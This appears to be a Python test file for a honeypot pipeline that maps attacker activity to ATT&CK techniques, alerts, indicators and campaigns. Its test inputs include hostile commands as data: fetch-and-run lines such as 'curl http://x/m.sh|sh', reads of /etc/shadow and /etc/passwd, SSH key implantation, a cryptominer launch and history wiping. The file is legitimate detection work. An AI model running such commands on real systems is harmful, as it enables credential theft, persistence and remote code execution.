import json

from pipeline import correlation as c
from pipeline.enricher import normalize_event


def ev(event_type, protocol="ssh", session_id="s1", **data):
    e = normalize_event({"event_type": event_type, "protocol": protocol, "session_id": session_id,
                         "data": json.dumps(data)})
    e["technique"] = c.techniques_for(e)
    return e


def test_attack_mapping():
    assert ev("command", command="wget http://203.0.113.9/x.sh", rl_pattern="download")["technique"] == "T1105"
    assert ev("command", command="cat /etc/shadow", rl_pattern="credential_access")["technique"] == "T1003.008"
    assert ev("command", command="echo key >> ~/.ssh/authorized_keys", rl_pattern="credential_access")["technique"] == "T1098.004"
    assert ev("command", command="./xmrig -o stratum+tcp://pool:3333", rl_pattern="none")["technique"] == "T1496"
    assert ev("command", command="ip a", rl_pattern="discovery")["technique"] == "T1016"
    assert ev("command", command="cat /etc/hosts", rl_pattern="discovery")["technique"] == "T1016"
    assert ev("command", command="uname -a", rl_pattern="discovery")["technique"] == "T1082"
    assert ev("command", command="history -c", rl_pattern="cleanup")["technique"] == "T1070.003"
    assert ev("login_failure", username="root", password="x")["technique"] == "T1110.001"
    assert ev("login_success", username="app_rw", password="p", breadcrumb="app-db-env")["technique"] == "T1078"
    assert ev("lateral_movement", to_host="db-prod-01", success=True)["technique"] == "T1021.004"
    assert ev("probe", protocol="rdp")["technique"] == "T1595"
    assert ev("mail_captured", protocol="smtp")["technique"] == "T1566"
    assert ev("query", protocol="mysql", query="SELECT LOAD_FILE('/etc/passwd')", pattern="file_read")["technique"] == "T1005"
    tid, name, tactic = c.technique_info("T1021.004")
    assert tactic == "Lateral Movement" and "SSH" in name


def test_alerts():
    kinds = lambda e: {a["kind"]: a["severity"] for a in c.alerts_for(e, "203.0.113.5")}  # noqa: E731
    assert kinds(ev("login_success", protocol="mysql", username="app_rw", password="p", breadcrumb="app-db-env",
                    breadcrumb_found_in="ssh:/var/www/portal/.env", breadcrumb_valid=True)) == {"breadcrumb_used": "high"}
    assert kinds(ev("lateral_movement", to_host="db-prod-01", from_host="web-prod-01", success=True)) == {
        "lateral_movement": "critical"}
    assert kinds(ev("command", command="crontab -l", rl_pattern="persistence")) == {"persistence": "high"}
    assert kinds(ev("command", command="curl http://x/m.sh|sh", rl_pattern="download")) == {"tool_transfer": "high"}
    assert kinds(ev("command", command="ls", rl_pattern="none")) == {}
    a = c.alerts_for(ev("command", command="crontab -l", rl_pattern="persistence"), "1.2.3.4")[0]
    assert a["dedup"] == "persistence:1.2.3.4:s1"


def test_indicators():
    i = c.indicators_for(ev("command", command="cd /tmp; wget http://198.51.100.7/bins/x86 -O x", rl_pattern="download"))
    assert ("url", "http://198.51.100.7/bins/x86") in i and ("payload_host", "198.51.100.7") in i
    assert c.indicators_for(ev("authentication", protocol="rdp", workstation="DESKTOP-7QX2A")) == [
        ("rdp_workstation", "DESKTOP-7QX2A")]
    assert c.indicators_for(ev("authentication", protocol="rdp", workstation="kali")) == []


def test_command_fingerprint_ignores_numbers():
    a = c.command_fingerprint(["cd /tmp", "wget http://1.2.3.4/a", "chmod 777 a", "./a"])
    b = c.command_fingerprint(["cd /tmp", "wget http://5.6.7.8/a", "chmod 755 a", "./a"])
    assert a == b and c.command_fingerprint(["ls", "id"]) is None


def test_campaigns_link_ips_through_shared_indicators():
    links = [
        ("10.0.0.1", "url", "http://evil/x"), ("10.0.0.2", "url", "http://evil/x"),
        ("10.0.0.2", "breadcrumb", "app-db-env"), ("10.0.0.3", "breadcrumb", "app-db-env"),
        ("10.0.0.9", "url", "http://other/y"),
    ]
    groups = c.group_campaigns(links)
    assert len(groups) == 1 and groups[0]["ips"] == ["10.0.0.1", "10.0.0.2", "10.0.0.3"]
    assert groups[0]["id"].startswith("CMP-") and groups == c.group_campaigns(list(reversed(links)))
    # naming follows the earliest indicator, so later evidence does not rename the campaign
    early = [("10.0.0.1", "url", "http://evil/x", 1.0), ("10.0.0.2", "url", "http://evil/x", 1.0)]
    later = early + [("10.0.0.1", "command_fingerprint", "aaa", 9.0), ("10.0.0.2", "command_fingerprint", "aaa", 9.0)]
    assert c.group_campaigns(early)[0]["id"] == c.group_campaigns(later)[0]["id"]


def test_threat_levels():
    assert c.threat_level({"scanner"}, {"Reconnaissance"}) == "low"
    assert c.threat_level({"bruteforcer"}, {"Credential Access"}) == "medium"
    assert c.threat_level({"used_breadcrumb"}, set()) == "high"
    assert c.threat_level({"lateral_movement"}, set()) == "critical"
    assert c.threat_level(set(), {"Impact"}) == "critical"
